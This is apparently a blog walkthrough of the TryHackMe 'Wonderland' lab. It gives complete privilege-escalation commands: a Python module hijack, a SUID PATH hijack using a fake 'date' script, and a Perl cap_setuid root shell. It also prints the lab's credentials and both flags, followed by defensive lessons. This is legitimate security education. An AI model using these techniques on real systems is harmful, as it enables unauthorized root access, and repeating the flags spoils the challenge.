---
layout: default
title: "TryHackMe Wonderland Writeup: Python Hijacking, PATH Hijacking and Linux Capabilities"
description: "A step-by-step TryHackMe Wonderland walkthrough covering web enumeration, steganography, hidden SSH credentials, Python module hijacking, SUID PATH hijacking, Perl capabilities, and both flags."
permalink: /writeups/wonderland/
date: 2026-12-28
author: Arpit Kumar
tags:
  - TryHackMe
  - Wonderland
  - Linux Privilege Escalation
  - Network Enumeration
  - Web Enumeration
  - Steganography
  - SSH
  - Python Module Hijacking
  - SUID
  - PATH Hijacking
  - Linux Capabilities
  - Perl
  - Cybersecurity
---

# TryHackMe — Wonderland Writeup

**Room:** [Wonderland](https://tryhackme.com/room/wonderland)  
**Platform:** TryHackMe  
**Difficulty:** Medium  
**Operating System:** Linux  
**Author:** Arpit Kumar

**Topics Covered:** Nmap, Gobuster, steganography, hidden web content, SSH enumeration, Python library hijacking, SUID binaries, PATH hijacking, Linux capabilities, and Perl privilege escalation.

> **Spoiler Warning:** This walkthrough contains the complete attack path and both room flags. Try the room independently before using the steps below.

---

## 1. Room Overview

Wonderland is a Linux-based TryHackMe room themed around *Alice's Adventures in Wonderland*. The challenge starts with a web server that provides a trail of clues. Following the trail and inspecting an image reveals a hidden hint, which leads to credentials for the `alice` account.

The privilege-escalation path has three stages:

1. `alice` to `rabbit` through Python module hijacking.
2. `rabbit` to `hatter` through a SUID binary that searches for `date` using the `PATH` environment variable.
3. `hatter` to root by abusing the `cap_setuid` capability assigned to Perl.

One unusual detail is that the flag filenames are intentionally placed in unexpected locations: `user.txt` is under `/root`, while `root.txt` is in Alice's home directory.

### Attack Path Overview

```text
Nmap enumeration
      |
      v
HTTP service on port 80
      |
      v
Discover /r/a/b/b/i/t/
      |
      +--> Extract hint from white_rabbit_1.jpg
      |
      v
Find hidden Alice SSH credentials in page source
      |
      v
SSH as alice
      |
      v
Python import hijacking (random.py)
      |
      v
rabbit
      |
      v
SUID teaParty + PATH hijacking (date)
      |
      v
hatter
      |
      v
Perl cap_setuid capability
      |
      v
root
```

---

## 2. Lab Setup and Target Information

Start the TryHackMe AttackBox (or connect through the TryHackMe VPN), then deploy the Wonderland lab machine.

Set the target IP provided by your own lab session:

```bash
export TARGET=YOUR_TARGET_IP
```

The target IP is assigned dynamically. Do not reuse an IP address from another person's walkthrough or an earlier lab session.

---

## 3. Enumeration — Nmap

I began with a TCP port and service scan to identify the exposed services.

```bash
nmap -Pn -sC -sV -oN nmap.txt "$TARGET"
```

For a complete TCP port sweep, use:

```bash
nmap -Pn -p- -T4 --min-rate 1000 -oN all-ports.txt "$TARGET"
```

### Relevant Services

The room commonly exposes these services:

| Port | Service | Purpose |
|---|---|---|
| `22/tcp` | SSH | Remote login; useful once credentials are discovered |
| `80/tcp` | HTTP | Web application and the initial enumeration path |

The web service was the best starting point. I opened `http://$TARGET/` in a browser and inspected the page before moving on to directory discovery.

---

## 4. Web Enumeration — Following the Rabbit

The homepage contains Alice-in-Wonderland-themed text and an image. I enumerated directories with Gobuster:

```bash
gobuster dir \
  -u "http://$TARGET/" \
  -w /usr/share/wordlists/dirb/common.txt \
  -t 40 \
  -o gobuster-root.txt
```

The `/r/` path is an important clue. I enumerated beneath it as well:

```bash
gobuster dir \
  -u "http://$TARGET/r/" \
  -w /usr/share/wordlists/dirb/common.txt \
  -t 40 \
  -o gobuster-r.txt
```

The pages provide short story clues. Following the repeated instruction to keep going, and the room's white-rabbit theme, leads to a path whose letters spell `rabbit`:

```text
/r/a/b/b/i/t/
```

I checked the final page and its HTML source rather than relying only on the rendered page:

```bash
curl -s "http://$TARGET/r/a/b/b/i/t/"
```

The source contains a paragraph hidden from normal page rendering with CSS. It reveals an SSH username and password:

```text
alice:HowDothTheLittleCrocodileImproveHisShiningTail
```

The hidden HTML is a useful reminder to inspect source code and not just what the browser visibly renders.

---

## 5. Steganography — Extracting the Rabbit Hint

The homepage image is named `white_rabbit_1.jpg`. I downloaded it for inspection:

```bash
wget "http://$TARGET/img/white_rabbit_1.jpg"
```

I checked the file with `steghide` and extracted its embedded content:

```bash
steghide info white_rabbit_1.jpg
steghide extract -sf white_rabbit_1.jpg
```

The extraction creates `hint.txt`. Its contents provide the clue:

```bash
cat hint.txt
```

```text
follow the r a b b i t
```

This confirms the directory path discovered during web enumeration:

```text
/r/a/b/b/i/t/
```

**Finding:** The JPEG contains a hidden text file that reinforces the rabbit-directory clue. The credentials themselves are exposed in the source of the final page.

---

## 6. Initial Access — SSH as Alice

Using the credentials found in the hidden HTML, connect over SSH:

```bash
ssh alice@"$TARGET"
```

Password:

```text
HowDothTheLittleCrocodileImproveHisShiningTail
```

After logging in, I enumerated Alice's home directory and checked the available sudo permissions:

```bash
whoami
id
pwd
ls -la /home/alice
sudo -l
```

The home directory contains `walrus_and_the_carpenter.py` and `root.txt`. The root flag file is not readable as Alice. The `sudo -l` output shows that Alice can run the Python script as `rabbit`:

```text
(rabbit) /usr/bin/python3.6 /home/alice/walrus_and_the_carpenter.py
```

This restricted command is the next privilege-escalation opportunity.

---

## 7. Privilege Escalation — Alice to Rabbit (Python Module Hijacking)

I inspected the Python script:

```bash
cat /home/alice/walrus_and_the_carpenter.py
```

The script imports Python's standard `random` module. Because the script is located in `/home/alice`, Python searches that directory when resolving imports. Alice can write to her own home directory, so a local file named `random.py` can shadow the standard-library module.

I created a replacement module that starts a shell:

```bash
cat > /home/alice/random.py <<'PY'
import os
os.system("/bin/bash")
PY
```

Then I ran the permitted command as `rabbit`:

```bash
sudo -u rabbit /usr/bin/python3.6 /home/alice/walrus_and_the_carpenter.py
```

The script imports the malicious local `random.py`, which starts a shell in the `rabbit` execution context. Verify the new identity:

```bash
whoami
id
```

Expected user:

```text
rabbit
```

**Why it works:** Python import resolution allows a local module to take precedence over a standard-library module when the script directory is searched first. The sudo rule runs the script as `rabbit`, so the imported file executes with that account's privileges.

---

## 8. Privilege Escalation — Rabbit to Hatter (SUID and PATH Hijacking)

As `rabbit`, I inspected the files in the home directory and checked the `teaParty` executable:

```bash
cd /home/rabbit
ls -la
file teaParty
ls -l teaParty
strings teaParty
```

The binary is a SUID program owned by `hatter`. Its strings indicate that it invokes the `date` command without using an absolute path. This creates a PATH-hijacking opportunity: if a writable directory is placed first in `PATH`, the program can resolve a malicious `date` executable before the system binary.

I created a replacement `date` command in `/tmp`:

```bash
cat > /tmp/date <<'SH'
#!/bin/bash
/bin/bash -p
SH
```

Made it executable and placed `/tmp` at the beginning of `PATH`:

```bash
chmod +x /tmp/date
export PATH=/tmp:$PATH
```

Then I ran the SUID binary:

```bash
./teaParty
```

The replacement `date` is executed by the SUID program. The `-p` option asks Bash to preserve the effective privilege level instead of dropping it. This provides a shell with Hatter's effective privileges.

I then inspected Hatter's home directory:

```bash
ls -la /home/hatter
cat /home/hatter/password.txt
```

The file contains:

```text
WhyIsARavenLikeAWritingDesk?
```

Use this password to switch to a normal Hatter login shell:

```bash
su hatter
```

Password:

```text
WhyIsARavenLikeAWritingDesk?
```

Verify the account:

```bash
whoami
id
```

**Why it works:** The SUID executable runs with its owner's effective UID. Because it resolves `date` through `PATH`, a user-controlled executable can be selected instead of the legitimate system command. The Bash `-p` option preserves the effective UID inherited from the SUID program.

---

## 9. Privilege Escalation — Hatter to Root (Perl Capability)

As `hatter`, I checked for Linux file capabilities:

```bash
getcap -r / 2>/dev/null
```

The important result is:

```text
/usr/bin/perl = cap_setuid+ep
```

The `cap_setuid` capability allows a process to change its user ID. Perl has been granted this capability, so it can change its UID to `0` and start a shell.

I used the following command:

```bash
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";'
```

Verify root access:

```bash
whoami
id
```

Expected identity:

```text
root
```

**Why it works:** `cap_setuid+ep` grants Perl the effective and permitted `CAP_SETUID` capability. The Perl code calls `setuid(0)` to switch to UID 0, then executes a shell.

---

## 10. Finding the Flags

Wonderland deliberately places the flag files in unexpected locations. Do not assume `user.txt` will be in the compromised user's home directory.

### User Flag

The `user.txt` file is located under `/root`:

```bash
cat /root/user.txt
```

```text
thm{"Curiouser and curiouser!"}
```

### Root Flag

The `root.txt` file is located in Alice's home directory:

```bash
cat /home/alice/root.txt
```

```text
thm{Twinkle, twinkle, little bat! How I wonder what you’re at!}
```

Copy the flags exactly, including their punctuation and quotation marks.

---

## 11. Final Results

| Stage | Technique | Result |
|---|---|---|
| Enumeration | Nmap and Gobuster | Identified SSH, HTTP, and the rabbit path |
| Hint discovery | Steghide | Extracted `hint.txt` from the JPEG |
| Initial access | Hidden HTML credentials + SSH | Logged in as `alice` |
| Alice → Rabbit | Python module hijacking | Shadowed `random` with a local module |
| Rabbit → Hatter | SUID + PATH hijacking | Replaced the `date` command |
| Hatter → Root | Perl `cap_setuid` capability | Changed UID to 0 |
| User flag | `/root/user.txt` | Retrieved |
| Root flag | `/home/alice/root.txt` | Retrieved |

### Attack Chain Summary

```text
white_rabbit_1.jpg
  -> steghide hint
  -> /r/a/b/b/i/t/
  -> hidden Alice credentials
  -> SSH as alice
  -> random.py import hijack
  -> rabbit
  -> teaParty SUID + malicious date in PATH
  -> hatter
  -> Perl cap_setuid
  -> root
```

---

## 12. Key Takeaways and Defensive Lessons

### 12.1 Hidden Web Content and Information Disclosure

Credentials were stored in HTML that was hidden with CSS. Hiding an element visually does not protect the data from anyone who can retrieve the page source.

**Defensive recommendations:**

- Never place credentials or secrets in client-delivered HTML.
- Treat all client-side source, comments, and hidden elements as public.
- Require server-side authorization for protected content.

### 12.2 Python Module Hijacking

The sudo-permitted Python script imported a module that could be shadowed by a writable file in the script directory.

**Defensive recommendations:**

- Do not run scripts as another user from directories writable by untrusted users.
- Avoid broad sudo permissions for scripts with unsafe import paths.
- Use protected, trusted locations for application code and dependencies.
- Review Python import resolution and dependency integrity.

### 12.3 SUID Programs and PATH Hijacking

The `teaParty` binary used a command name instead of an absolute executable path. This allowed a user-controlled `date` command to be found first through `PATH`.

**Defensive recommendations:**

- Avoid SUID binaries that invoke external commands through an untrusted `PATH`.
- Use absolute paths for required system utilities.
- Sanitize environment variables in privileged programs.
- Remove unnecessary SUID bits and audit privileged executables.

### 12.4 Excessive Linux Capabilities

Perl had the `cap_setuid` capability, allowing it to change its process UID to root.

**Defensive recommendations:**

- Avoid assigning powerful capabilities to general-purpose interpreters such as Perl.
- Audit capabilities with `getcap -r /`.
- Grant only the minimum capabilities required by a service.
- Review file capabilities during system hardening.

---

## 13. Conclusion

Wonderland demonstrates how several individually avoidable weaknesses can be chained into a complete Linux compromise. The initial foothold comes from information exposed by the web application, while the privilege-escalation stages rely on Python import resolution, unsafe SUID command execution, and an excessive Linux capability.

The main lesson is to review the entire execution chain: what data is exposed by the application, which files and directories are writable, how privileged programs resolve commands and imports, and which capabilities are assigned to installed binaries.

**Room objective:** Both the user and root flags are recoverable through the attack path documented above.

---

## 14. References and Further Reading

- [TryHackMe — Wonderland](https://tryhackme.com/room/wonderland)
- [Python documentation — Modules](https://docs.python.org/3/tutorial/modules.html)
- [Linux `capabilities(7)` manual](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [GTFOBins — Perl](https://gtfobins.github.io/gtfobins/perl/)
- [Steghide documentation](https://steghide.sourceforge.net/documentation.php)

---

**Written by Arpit Kumar**  
Cybersecurity | TryHackMe | CTFs | Linux | Networking | Web Security | Ethical Hacking

[GitHub](https://github.com/arpitkumar28) | [TryHackMe Writeups Repository](https://github.com/arpitkumar28/TryHackMe)

*This walkthrough is for educational purposes and documents activity in an authorized TryHackMe lab. Do not use these techniques against systems without explicit permission.*
